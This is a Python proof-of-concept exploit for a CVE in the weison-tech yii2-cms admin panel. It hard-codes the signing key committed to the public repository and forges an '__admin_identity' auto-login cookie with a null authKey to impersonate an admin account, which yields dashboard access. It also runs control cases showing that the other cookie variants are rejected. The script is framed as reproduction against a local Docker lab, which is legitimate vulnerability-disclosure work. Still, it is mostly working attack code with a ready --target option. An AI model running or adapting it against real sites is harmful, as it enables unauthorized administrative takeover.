#!/usr/bin/env python3
"""CVE-2026-138096 -- weison-tech/yii2-cms admin auto-login identity cookie.

The admin ``yii\\web\\User`` component runs with ``enableAutoLogin => true``.
On every request where the session has no identity it calls
``loginByCookie()`` -> ``getIdentityAndDurationFromCookie()``, which reads
``__admin_identity``, json-decodes ``[id, authKey, duration]`` and calls
``$identity->validateAuthKey($authKey)``.

``core\\modules\\admin\\models\\Admin::validateAuthKey()`` compares against
``$this->authKey``. ``Admin`` has no ``auth_key`` column and no magic getter,
so that read is ``null``; ``getAuthKey()`` correspondingly returns nothing. The
comparison therefore succeeds when the cookie supplies JSON ``null``.

The cookie itself is signed, not encrypted -- but the signing key is the literal
string committed in ``protected/core/config/web.php``. Anyone who can read the
public repository can mint the signature.

The control matrix below separates three distinguishable failures. Only the
last one grants access:

    no cookie                  -> 302 to the login page
    signed, wrong key          -> 302   (signature is checked, and works)
    signed, key right, authKey -> 302   (a wrong authKey is still rejected)
    signed, key right, id=999  -> 302   (a nonexistent id is still rejected)
    signed, key right, id=1, authKey null -> 200, dashboard

Usage:
    python3 poc.py                 # start via `docker run -itdP`, discover the port
    python3 poc.py --target URL    # drive an already-running lab
    TARGET=... python3 poc.py      # same, via the environment
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import re
import subprocess
import sys
import urllib.parse

import lab

try:
    import requests
except ImportError:
    sys.exit("needs requests: python3 -m pip install requests")

# Committed in protected/core/config/web.php at 64888f28 (the commit the CVE's
# issue reference names). Not a secret -- it is in the public repository, and
# that is the whole problem.
PUBLISHED_KEY = "-gNKYqb_o_977zXvr20qSpO0DXmZ3YQP"
COOKIE_NAME = "__admin_identity"
LOGIN_MARKER = 'name="LoginForm[password]"'
DASHBOARD_MARKER = "News Count"


def php_serialize_str_pair(a: str, b: str) -> bytes:
    """PHP serialize() of a two-element list of strings.

    Yii signs ``serialize([$cookieName, $cookieValue])`` and the value is sent
    as that string prefixed with its own hex HMAC. Only this one shape is
    needed; a general serializer would be more code with no extra coverage.
    """
    ab, bb = a.encode(), b.encode()
    return b'a:2:{i:0;s:%d:"%s";i:1;s:%d:"%s";}' % (len(ab), ab, len(bb), bb)


def forge(key: str, admin_id: int, auth_key, duration: int = 3600) -> str:
    """Build an __admin_identity cookie value the app will accept."""
    value = json.dumps(
        [admin_id, auth_key, duration], separators=(",", ":")
    )
    payload = php_serialize_str_pair(COOKIE_NAME, value)
    sig = hmac.new(key.encode(), payload, hashlib.sha256).hexdigest().encode()
    return urllib.parse.quote(sig + payload, safe="")


def probe(target: str, cookie: str | None, path: str = "/admin.html") -> tuple[int, str]:
    headers = {"Cookie": f"{COOKIE_NAME}={cookie}"} if cookie else {}
    r = requests.get(target.rstrip("/") + path, headers=headers,
                     allow_redirects=False, timeout=15)
    return r.status_code, r.text


def classify(code: int, body: str) -> str:
    if LOGIN_MARKER in body:
        return "login form (denied)"
    if DASHBOARD_MARKER in body:
        return "admin dashboard (granted)"
    if code in (301, 302, 303, 307):
        return "redirect (denied)"
    return "unexpected"


def key_from_container(container: str) -> str | None:
    """Read the key out of the running container, for the local lab only.

    A remote attacker does not have this; they read it off GitHub. Passing
    --key from the published repository is the honest reproduction of the
    remote case, so this is only a fallback that makes local reruns painless.
    """
    try:
        out = subprocess.run(
            ["docker", "exec", container, "grep", "-o",
             r"cookieValidationKey' => '[^']*'",
             "/app/protected/core/config/web.php"],
            capture_output=True, text=True, timeout=20, check=True).stdout
    except (subprocess.SubprocessError, FileNotFoundError) as exc:
        print(f"note: could not read key from container ({exc})", file=sys.stderr)
        return None
    m = re.search(r"cookieValidationKey' => '([^']*)'", out)
    return m.group(1) if m else None


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default=None,
                    help="lab base URL; default starts one via docker run -itdP")
    ap.add_argument("--key", default=None,
                    help="signing key; defaults to the value published in web.php")
    ap.add_argument("--id", type=int, default=1, help="admin row id to impersonate")
    ap.add_argument("--container", default=None,
                    help="container name, for the key fallback")
    ap.add_argument("--skip-container-key", action="store_true",
                    help="do not read the key out of the container")
    args = ap.parse_args()

    args.target = args.target or lab.target()
    if args.container is None:
        names = subprocess.run(
            ["docker", "ps", "--filter", f"ancestor={lab.IMAGE}",
             "--format", "{{.Names}}"],
            capture_output=True, text=True).stdout.split()
        args.container = names[0] if names else None

    key = args.key
    key_source = "--key"
    if key is None:
        key = PUBLISHED_KEY
        key_source = "github.com/weison-tech/yii2-cms web.php"
    if not args.skip_container_key and args.container:
        in_container = key_from_container(args.container)
        if in_container and in_container != key:
            print(f"WARN: deployed key {in_container!r} differs from the "
                  f"published key {key!r}; the deployed one is what matters",
                  file=sys.stderr)
            key = in_container
            key_source = f"container {args.container}"

    print(f"target      {args.target}")
    print(f"signing key {key}  (from {key_source})")
    print(f"impersonate admin id {args.id}")
    print()

    rows = [
        ("A no cookie", None),
        ("B signed, wrong key", forge("not-the-published-key", args.id, None)),
        ("C signed, key right, authKey='guessed'",
         forge(key, args.id, "guessed-auth-key")),
        ("D signed, key right, id=999999",
         forge(key, 999999, None)),
        ("E signed, key right, authKey=null",
         forge(key, args.id, None)),
    ]

    results = {}
    for label, cookie in rows:
        code, body = probe(args.target, cookie)
        verdict = classify(code, body)
        results[label] = verdict
        print(f"{label:42} HTTP {code:<4} {verdict}")

    print()
    failures = []
    expected = {
        "A no cookie": "denied",
        "B signed, wrong key": "denied",
        "C signed, key right, authKey='guessed'": "denied",
        "D signed, key right, id=999999": "denied",
        "E signed, key right, authKey=null": "granted",
    }
    for label, want in expected.items():
        got = results[label]
        ok = want in got
        if not ok:
            failures.append(f"{label}: wanted {want}, got {got}")

    if failures:
        print("FAIL")
        for f in failures:
            print("  " + f)
        return 1

    print("PASS -- access is granted only by the forged cookie, and the four "
          "controls fail for the reason they should")
    return 0


if __name__ == "__main__":
    sys.exit(main())
